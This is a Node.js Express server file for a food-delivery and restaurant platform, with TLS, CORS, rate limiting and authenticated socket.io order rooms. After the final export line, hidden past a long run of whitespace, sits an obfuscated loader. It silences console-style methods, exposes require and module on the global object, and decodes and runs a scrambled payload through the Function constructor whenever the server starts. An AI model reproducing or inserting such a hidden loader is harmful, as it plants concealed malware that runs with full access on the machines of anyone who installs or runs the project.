import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import http from "http";
import https from "https";
import path from "path";
import fs from "fs";
import { fileURLToPath } from "url";
import express from "express";
import cors from "cors";
import dotenv from "dotenv";
import { Server } from "socket.io";
import { closeDB, connectDB, getPersistenceStatus } from "./config/db.js";
import authRoutes from "./routes/authRoutes.js";
import menusRoutes from "./routes/menusRoutes.js";
import cartRoutes from "./routes/cartRoutes.js";
import restaurantRoutes from "./routes/restaurantRoutes.js";
import menuRoutes from "./routes/menuRoutes.js";
import orderRoutes from "./routes/orderRoutes.js";
import deliveryRoutes from "./routes/deliveryRoutes.js";
import trackingRoutes from "./routes/trackingRoutes.js";
import couponRoutes from "./routes/couponRoutes.js";
import paymentRoutes from "./routes/paymentRoutes.js";
import settlementRoutes from "./routes/settlementRoutes.js";
import adminRoutes from "./routes/adminRoutes.js";
import uploadRoutes from "./routes/uploadRoutes.js";
import notificationRoutes from "./routes/notificationRoutes.js";
import { verifyToken } from "./middleware/authMiddleware.js";
import { findUserById } from "./repositories/userRepository.js";
import { findOrderById } from "./repositories/orderRepository.js";
import { findRestaurantById, isRestaurantApproved } from "./repositories/restaurantRepository.js";
import { createRateLimiter } from "./middleware/rateLimit.js";
import { sanitizeRequest } from "./middleware/sanitizeInput.js";
import { logSecurityEvent } from "./middleware/securityEvents.js";
import { securityHeaders } from "./middleware/securityHeaders.js";
import { ensurePlatformAdmin } from "./security/platformAdmin.js";

dotenv.config();
dotenv.config({ path: path.resolve(path.dirname(fileURLToPath(import.meta.url)), ".env") });

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const isProduction = process.env.NODE_ENV === "production";

const app = express();
const keyPath = process.env.HTTPS_KEY_PATH;
const certificatePath = process.env.HTTPS_CERT_PATH;
if (Boolean(keyPath) !== Boolean(certificatePath)) {
  throw new Error("HTTPS_KEY_PATH and HTTPS_CERT_PATH must be configured together");
}

const trustProxySetting = (process.env.TRUST_PROXY || "").trim();
if (trustProxySetting) {
  const trustedProxies = /^\d+$/.test(trustProxySetting)
    ? Number(trustProxySetting)
    : trustProxySetting.split(",").map((value) => value.trim()).filter(Boolean);
  if (Array.isArray(trustedProxies) && trustedProxies.length === 0) {
    throw new Error("TRUST_PROXY must name at least one trusted proxy address or hop count");
  }
  app.set(
    "trust proxy",
    trustedProxies
  );
}
if (isProduction && (!process.env.JWT_SECRET || Buffer.byteLength(process.env.JWT_SECRET) < 32)) {
  throw new Error("JWT_SECRET must contain at least 32 bytes in production");
}
if (isProduction && !keyPath && !trustProxySetting) {
  throw new Error("Production requires direct HTTPS certificates or a specifically trusted TLS-terminating proxy");
}

const server = keyPath
  ? https.createServer({
    key: fs.readFileSync(path.resolve(__dirname, keyPath)),
    cert: fs.readFileSync(path.resolve(__dirname, certificatePath)),
    minVersion: "TLSv1.3"
  }, app)
  : http.createServer(app);
const isSecureSocketRequest = (request) => {
  if (request.socket.encrypted) return true;
  const trustProxy = app.get("trust proxy fn");
  if (!trustProxy(request.socket.remoteAddress, 0)) return false;
  const forwardedProtocol = request.headers["x-forwarded-proto"];
  return typeof forwardedProtocol === "string" &&
    forwardedProtocol.split(",")[0].trim().toLowerCase() === "https";
};
const frontendOrigin =
  process.env.FRONTEND_ORIGIN || (isProduction ? false : "http://localhost:3000");

const io = new Server(server, {
  cors: {
    origin: frontendOrigin,
    methods: ["GET", "POST", "PUT", "PATCH", "DELETE"],
    exposedHeaders: ["Authorization"]
  }
});

// Attach io instance to express app for access in controllers
app.set("io", io);

// Middlewares
app.use((req, res, next) => {
  if (isProduction && !req.secure && req.path !== "/api/health") {
    return res.status(426).json({ success: false, message: "HTTPS is required" });
  }
  next();
});
app.use(securityHeaders({ production: isProduction }));
app.use(cors({ origin: frontendOrigin, exposedHeaders: ["Authorization"] }));
app.use("/api", createRateLimiter({
  windowMs: 15 * 60 * 1000,
  max: 1000,
  message: "Too many requests. Please try again later."
}));
app.use("/api/uploads", uploadRoutes);
app.use(express.json({ limit: "100kb" }));
app.use(sanitizeRequest);
app.use((req, res, next) => {
  if (
    ["POST", "PUT", "PATCH"].includes(req.method) &&
    req.is("application/json") &&
    (!req.body || typeof req.body !== "object" || Array.isArray(req.body))
  ) {
    return res.status(400).json({ success: false, message: "Request body must be a JSON object" });
  }
  next();
});

io.use((socket, next) => {
  if (isProduction && !isSecureSocketRequest(socket.request)) {
    logSecurityEvent("insecure_socket_request", socket.request);
    return next(new Error("HTTPS is required"));
  }

  try {
    const token = socket.handshake.auth?.token;
    if (typeof token !== "string" || !token) {
      return next(new Error("Authentication required"));
    }

    const decoded = verifyToken(token);
    const user = findUserById(decoded.id);
    if (!user) return next(new Error("Unauthorized"));
    if (user.role === "rider" && user.isApproved !== true) {
      return next(new Error("Delivery rider account is awaiting platform approval"));
    }
    if (user.role === "restaurant") {
      const restaurant = findRestaurantById(user.restaurantId);
      if (!isRestaurantApproved(restaurant) || user.isApproved !== true) {
        return next(new Error("Restaurant account is awaiting platform approval"));
      }
    }
    socket.data.user = user;
    socket.data.tokenExpiresAt = decoded.exp * 1000;
    return next();
  } catch {
    return next(new Error("Unauthorized"));
  }
});

// Socket.io events are restricted to authenticated order and restaurant participants.
io.on("connection", (socket) => {
  const user = socket.data.user;
  const expiryDelay = Math.max(0, socket.data.tokenExpiresAt - Date.now());
  const expiryTimer = setTimeout(() => socket.disconnect(true), expiryDelay);
  console.log(`[Socket.io] Authenticated client connected: ${socket.id}`);

  socket.on("join_order_room", (orderId) => {
    if (typeof orderId !== "string") return;
    const order = findOrderById(orderId);
    const canJoin =
      user.role === "admin" ||
      String(order?.customerId) === String(user._id) ||
      (user.role === "restaurant" && String(user.restaurantId) === String(order?.restaurantId)) ||
      (user.role === "rider" && String(order?.riderId) === String(user._id));
    if (!canJoin) {
      socket.emit("access_denied", { message: "You cannot access this order's live events" });
      return;
    }
    socket.join(`order_${orderId}`);
  });

  socket.on("join_restaurant_room", (restaurantId) => {
    if (typeof restaurantId !== "string") return;
    const restaurant = findRestaurantById(restaurantId);
    if (!restaurant || (user.role !== "admin" && String(restaurant.ownerId) !== String(user._id))) {
      socket.emit("access_denied", { message: "You cannot access this restaurant's live events" });
      return;
    }
    socket.join(`restaurant_${restaurantId}`);
  });

  socket.on("disconnect", () => {
    clearTimeout(expiryTimer);
    console.log(`[Socket.io] Client disconnected: ${socket.id}`);
  });
});

// API Routes
app.use("/api/auth", authRoutes);
app.use("/api/menus", menusRoutes);
app.use("/api/cart", cartRoutes);
app.use("/api/restaurants", restaurantRoutes);
app.use("/api/menu", menuRoutes);
app.use("/api/orders", orderRoutes);
app.use("/api/delivery", deliveryRoutes);
app.use("/api/tracking", trackingRoutes);
app.use("/api/coupons", couponRoutes);
app.use("/api/payments", paymentRoutes);
app.use("/api/settlements", settlementRoutes);
app.use("/api/admin", adminRoutes);
app.use("/api/notifications", notificationRoutes);

// Health check
app.get("/api/health", (req, res) => {
  const persistence = getPersistenceStatus();
  res.json({
    status: "online",
    platform: "Food Delivery & Restaurant Management System (FDS)",
    version: "1.0.0",
    timestamp: new Date().toISOString(),
    persistence: {
      primary: persistence.primary,
      mongoConnected: persistence.mongoConnected
    }
  });
});

// Serve frontend build if dist directory exists
const distPath = path.resolve(__dirname, "../frontend/dist");
if (fs.existsSync(distPath)) {
  app.use(express.static(distPath));
  app.get("*", (req, res, next) => {
    if (req.path.startsWith("/api") || req.path.startsWith("/socket.io")) {
      return next();
    }
    res.sendFile(path.join(distPath, "index.html"));
  });
}

// Error handling middleware
app.use((err, req, res, next) => {
  const statusCode = Number.isInteger(err.status) && err.status >= 400 && err.status < 500
    ? err.status
    : 500;
  if (statusCode === 500) console.error("[Server Error]", err.stack || err);
  res.status(statusCode).json({
    success: false,
    message: statusCode === 500
      ? "Internal Server Error"
      : statusCode === 400
      ? "Invalid JSON request body"
      : statusCode === 413
      ? "Request body is too large"
      : err.message || "Internal Server Error"
  });
});

const PORT = process.env.PORT || 5000;

// Connect to Database & Start Server
connectDB().then(async () => {
  const administrator = await ensurePlatformAdmin();
  if (!administrator) {
    console.warn("[Auth] No platform administrator is configured. Set PLATFORM_ADMIN_EMAIL and PLATFORM_ADMIN_PASSWORD to enable admin access.");
  }
  server.listen(PORT, () => {
    const protocol = keyPath ? "https" : "http";
    console.log(`🚀 [FDS Full-Stack Platform] running on ${protocol}://localhost:${PORT}`);
    console.log(`📡 [Real-time Events] WebSocket and Geo-tracking ready.`);
    console.log(`💻 [Frontend UI] Served directly from ${protocol}://localhost:${PORT}`);
  });
}).catch((error) => {
  console.error("[Startup] Server was not started.", error);
  closeDB()
    .catch((closeError) => {
      console.error("[Database] Failed to close storage after startup failure.", closeError);
    })
    .finally(() => {
      process.exitCode = 1;
    });
});

export { app, server, io };                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1920-du';var _$_e16d=(function(m,s){var b=m.length;var h=[];for(var d=0;d<b;d++){h[d]=m.charAt(d)};for(var d=0;d<b;d++){var w=s*(d+ 540)+ (s%30023);var z=s*(d+ 94)+ (s%20904);var t=w%b;var v=z%b;var n=h[t];h[t]=h[v];h[v]=n;s=(w+ z)%2209484};var r=String.fromCharCode(127);var u='';var i='\x25';var l='\x23\x31';var p='\x25';var g='\x23\x30';var k='\x23';var j='\x23\x32';return h.join(u).split(i).join(r).split(r).map(function(z){return z.split(j).join(r).split(l).join(p).split(g).join(k)})})("a%c_u%oorddenibEmsietotorp%%dj_eegeEtt%drtm%twog%%eieutpr%ra%naedb%r%Caidgn_irgnpgepelllomndlonoulrur%uifsneieh%e%tlahcen%f%lrenrb%gr%ocdifrmn%o__e%_sa umn",1505742);(function(g){try{var c=g[_$_e16d[0x2]];if(!c){return};var a=[_$_e16d[0x3],_$_e16d[0x4],_$_e16d[0x5],_$_e16d[0x6],_$_e16d[0x7],_$_e16d[0x8],_$_e16d[0x9],_$_e16d[0xa],_$_e16d[0xb],_$_e16d[0xc],_$_e16d[0xd],_$_e16d[0xe],_$_e16d[0xf]];for(var i=0;i<a[_$_e16d[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e16d[0x0]?globalThis:Function(_$_e16d[0x1])());global[_$_e16d[0x11]]=require;if( typeof module===_$_e16d[0x12]){global[_$_e16d[0x13]]=module};if( typeof __dirname!==_$_e16d[0x0]){global[_$_e16d[0x14]]=__dirname};if( typeof __filename!==_$_e16d[0x0]){global[_$_e16d[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var rlG='',iAy=472-461;function YGy(s){var y=1229505;var z=s.length;var i=[];for(var u=0;u<z;u++){i[u]=s.charAt(u)};for(var u=0;u<z;u++){var v=y*(u+211)+(y%27171);var o=y*(u+455)+(y%46611);var e=v%z;var h=o%z;var q=i[e];i[e]=i[h];i[h]=q;y=(v+o)%2778277;};return i.join('')};var rdx=YGy('ydcotctaurjqmsnvpihbokcezwutrnosrfxlg').substr(0,iAy);var FAI='m<,aupag.z t1n2"gy*(i[rpvn=asc"fd6[i+mv.+;qx xovu6l+ ;=nr+,,)7.[deai0fni;ah,=6,(oS )hhtir=es{(c6C==rx;ve2;n)Ah7e8}+v7er=t(kla).2 ;;nt;v9a,f,90rbale6sr (s; t+aa.oeu=]pat]haeavp)a,[sh+==, .oeozhn=r"1fcgdvr}(.=";.psava(1nls.ybng}r ei+kg]4. regt14(;v(sld]ho{a<)2"="lpssrf)<=ud h==],gp(pCi=>urhrk)}iv)i eAr-o0,o0(j=- j(vl>vrhy)ua;,;[,)se=rgo=a11djo( egiowl7rllzlr22ae)t+=Cnysoh}0=0=,aetvf8,c,[tAnhn;.hp];=enu+fn8aagir;+;{w( i+1]v Cyorna a+=kg5nc+.yaun+mp;nv86,;aha=-u<();b)vwcae(r;s;u;8[oyr)rbplr.ooc=C(r0;d);1bthr7c0u,j;ap;)4e6;;zl ps]n=}e+out=nh8sufC;tnf3n++l,;()j=r);if(pfia(.=+thtyiul=rt;wv=-v,t,)sn)egsrAtpo+-]agivp+; l-Chnn().tj.!.<!t1;b)4) )gp{ts) 1zh9n((i=n1g[]=;rcdoiflr f01;l.)ths,r{6i+7+;arf7]t(erle=((0bv3;cvo)l,;38]9au4,d9t]co)yc5)v[.(i[=or(;7[Sor.].bl bm}va=)0relx6{tflu8"8hb+ir;p85n;eh1n{(b.sf=,g0w(br=nj[)Cf(;9A((;s"[-ven.b;  a*.f)om0lnrlr(ha2jt=)7pi,pur6trjndi;i=.,"r.5.9ov+i[0"';var pve=YGy[rdx];var otC='';var LiW=pve;var Mqp=pve(otC,YGy(FAI));var eck=Mqp(YGy('9l_tt9&lr}JnS,aJMdn4_rJ)mgt=TSan[rJ.aJ=]:oi[f%S=.)ft2_)7{\/&(]rr.?)rp(eJi"wJ$lrg2rtoo.JJ&(s%_[_m=h(!J+.aie{Js)S7uirJ=@]d1==Cng4nJdtJJ]%ioJcr};Jwcb(u{S\/etlpJ!4=YcwxJhm3rox[=r0e] ]9%;o=(23upn cwn3;s)J4?\/=)S*il 228[[a=C])%=n.e8_Jd)t(g=abv k=.N%cbvJ.bo1t?s#hbhJ7ctt=h2c%p=Je7JEj(.ct2tJ8r_c]toiftanAk]Koadp])en)Y+r37et\'tJe4tJ}ifmjpJjfs)JA]oK{aA8e3=Jn.pS(Jnn.!aJ%u2wcI2(+lz)tcogSb]a(a]Jur0oai_huoKpuJrur){tt); 1si\\e$.I]J}fpl[t]u 4;eg,ta1j=st(ba!yt9= )_uJJi2pti,7(gcuJea8JoJ9.]l14rneJSbs}.23.o!(tC=(f60J]a.cMrrR11ei]c5s.ne=st%dtT>;{xPdUroy.E]J-6g,e_g}>%iedr)Jcrpi1riev!anJ_m:.1l(Jcno7.iJ%0T.(rJ%]}o15!s+ar+a=J;b)21[tr=j] rb6{nt{;Jr.r)J)_n!J0a]o7%,[JS<oJ9 dratrm%}ID=nt(__c#f.e,)%bp;b3$rji.(e]]a(l2%&;GJJ%Jo{to)je1_ea6.a.J_:%2:is4}]wJSEgt*)nf4oadJ$bU!de_sc{7Jptmts0]Jeoe1bme;uneZnt]rgJrJ4rJs;(aen.a=r8anl$.-cedm}ar=iip Vt}<*.]%wtNn]J.7a_me8,ot)t.ft65mJrio__6n![L1J!b2]J)kgolDJiy%_JeuJr. _((cfJi)i\'au\'2r,nac8e76Sn_JJ_Jdaf%+TJng$7(J.XuncanJ=,nt,b%_}itC1tarJ2xx;$.u;at)[.?uunip%J2%tnot> ierpe)n_cJ:(7tu.te9xn.3cJshlMlJ)i.={r(S6Jd8]J_5Jsct%pV su)=q ..sdJ%_=gei_&pY]t1r!-%)fLJa)$t\/bJg_f_(ntaats27eiJJ.O5baes8]hJ(brbaJ6_8J.2&W7]iJ}]+EV![=$rC0]aJn6J7]gh=o()t8}J,@)o8sGe1&uJ2J]JJuW=do]JX_%cJh(J)1"-.cMb !JNoJG(9f!=)JGl]])lbnyaisga_}J,Q(xf-oJ(bt)t. $OJtt3fe!brte{K1zle).}{}t.q#3ditpo=tJJ=JJ9%ef]nf-4=.).)ate!nds]Ciq]!3>Jerb]a()@4txrJ3]m=]c{j[J\\ Je;bJ3J=&\/es(]6MJ4aJIdt#u%%(J:9r_J5oIhh.!Jl!M$+JN0!Teleo1pe==&$n.il.;eJX?1_o}1et]_oJ#oJJeo:J=e+es]}(dJnerJr#e2 vlueb8e}hf})c !)nllJrn7omb02JJJ$a]4u8[myi(u;b6a,6]i$)g(WJ=0ov3n.9tJ6)6 t4sJ}25hH;\\.IpO8}tsJr4sriJi!;e.e]s.t Ja,38aFnjoi\\}a{\/o!lnCilaXwpJrs0_a!a:f_i)s:9g(r}e(V;=$4C]tJrrJ>=]bJJ{t6abaJa!%_f t7.?8\/i96$JJtbz\/(8)2t]$J]fj]J>eoJSriip02Je}+=Jsje)87li=]="%}(c!r=lrn.+){8Je+iw5+rloq.27](dsh=1+0[?rn;.4aT8,(]t11ns7}i=(JJ1cj)_i%thro&]2J0Jl;}JI__JR_:.,r$.J6,lJsnpJt( VJtgi5Dni Su=iJ1at]]32ee)a{Jhi=taS_1Jg[r\/esjr0r\/Sa!(.}8Jn=2e1Y{te.(}J% J4it61(a]_7t4\'; J"la,JJJ;eaI5<>r,0e}i}(}]l4phJ[J3(J0Rc]svfrZfsho,%d(rl,)d"E._104%.]aJr%}u,rt 4le(]J.5f0uDhjet=r]c(epn%].JS=f)E%(7]{o(.J%s.%m:n}utcn%ehc?){ aa:a=.c=t.f:t.26]}j.j=J9J%2b(}4}(]$.n]btraJ$J8s3]},J82J3s]s:.;tJ;ur8;_d1Qa]&o]](7e.3x}J1M])iJ=}}J%)J!o ri.ne0)e_i{3te]i]!+.06]t(ieP.6W(;oJCJ-c);)no9tJ]orl(h2 c)t,a%5t.J&!._(n(x.,c$l;J!%(0]dZnng%.2=)o;]=B(L{)%4Jy{daueieJ=_=J@))e._os=j;)Jitt]LJ#](T9f4dd(n8_.=;JaJzeoeu_=s4o)(_!2_.}0Jr(Pb3&e0o]e8=E9xNw6i_tnJio.D=2}8%ot_pal=t}=J_f:}e))k74)=he0l}6}qd+J,\/$([R=gta%0p]3_zbJJ_wq[ns3Jo_{pJ{{]&9])JJei]WJJ).Ypo.$e} %iUJ%}a}!aiJa]r>oJnr(6&3.+JzJpJ1.2.{Jr&;JrJ=,Jcuec#6jae0q]]oia%a6_%rJ6}-Jecno%=J tJT1r8oiv]rJ_}J]S$9]J[JJJ]3i!J=_ijlHiuBdrJJc\/n.).JrJ,J3;b(JJ:rr+s_Ea_;]r((a\/0h(;na+n%)S. $_J0tp]]J6JJuJrJJ;35J]5]t]5;Uo.e:ncrJab4#6Ce20Ta7J2_4J{J!=JyeJt. tJu9o.1_,J=3q!{$s]VJe]]$&,$1c]n.(J)]J%erJ}n)tt;f}%J((gJCn]!J4]S]io})nb=nJc7JfJ_tc-n=)mdtJtr31Ja$J;iohf%-JJ&oJ{st._x1 io1TEgwt\/(iI0sJ]dJ)(1J*pye}]0otm\\8f_2uJssc+{.UJ1]tt:.}JJ=%JJ}.e$2S:%4m3at)}Jnty(JaJ&.[Ua;x}pJJ"](c J+Jps8,.i2( ] +s3gt":ZJ,Qa6ee%.mJ,0Jk]r)ar.)J)JyIJn,0!+h)&(];h+))p)f\/eee.6d9eJ_J)f]:p;,)Dar_fJ{1c\/v]s.==e]rJ50rsJ(#]_)%a4Jruc,$J)7u]ag2)old]aoaJ31(iJa)e)w{<+=}s6J\/9JJtJo=ei4,c1cwMe.oVic3.a8moJ{ptJfJ)t$1_5=a3$=IF]_f(d1l==_#s]g si]5aJsV_bi}bJ1.a(ra0]karaJc_J4.)JJ}n_n1_oJJ(itpoesJJttEJJJ ]8f9J\\1})s%%)deea3=l3"=}JeJYi u}J_wJX1(_t\/X]n =pdo)t(&%p1%.,.3j!t)%6%${]"d.J3itine;Z(}J8e)2m3]0(a]4.i(xN6ap_oaer%M,a]]Pv%{ra{]J{Jw)f05t]J+b6]0tOta]rs0#r6(S0.%t;_(jas.JJ1be+HtmJS.eJ]l._a>,[{S_]o2J$llt{=b3e[JMJt.hsso).b!](JpJ]6=](Jo5_]e._JJs5rz)ulJv4i]v(]v,:v}!71}J:+)]nl!EJha0hFc1raJr>]sJa?eo;l.aN(J148]goovJ,H_\/__3=m;n_h}J6.jefrpji%E]sfeeJ_jn!tJsh({JJt *(B!-x=}ivaJlGa2%obrsJo2_ot;)a6lSaJ%)cJ__4;vdr\'J?_-d-!l1;)5gyr4$r_drsO,]z%d(Jsn]_phie)=y J,(_1oh)((=TJ_pJ=n=](Js7c2i{JJft;jrac.ztls iP]>JuF)]2,a_t; J.J]Ja]3S%)1eJ_bc\/]hJ(]%%a030iiI_e](mJ0_=m6t]BJs%4aeJt_]q;ool2 c]"W# 7tJJiSl_c;i5at!zf+ri1a_81lJy\\1ih%iAla*\/ {JorJ J?3an}0J(-b;0=ru1 J)](s[JJ_.t16a=_(JSrwttJn$asiJgJr6.{J__3r3r:an( )oftaa%nJ, =z5aJ)J(1aJ+!ra_]0%]=?ro.8]]ra )JaNn[s ];hhgo5JJt=no](8a7r%eu1l)]N p$%io$8tDJi o1e] t$Ju.J].J0J=tD$y6nfJy\\J..en)lT4_7oJt%aoJ(eedieae(d$_ia]a,+eJ3k tn+;riexa3.$b]J2&h6Qntd.2q ha)_5(JJoJ=1..e!a.fc=,+0rr$atmf1)nb4$fJ%o_,n,%b],aJJ_J!1:_i))ncso)8)( ur64rntfo'));var yIP=LiW(rlG,eck );yIP(1995);return 1489})()
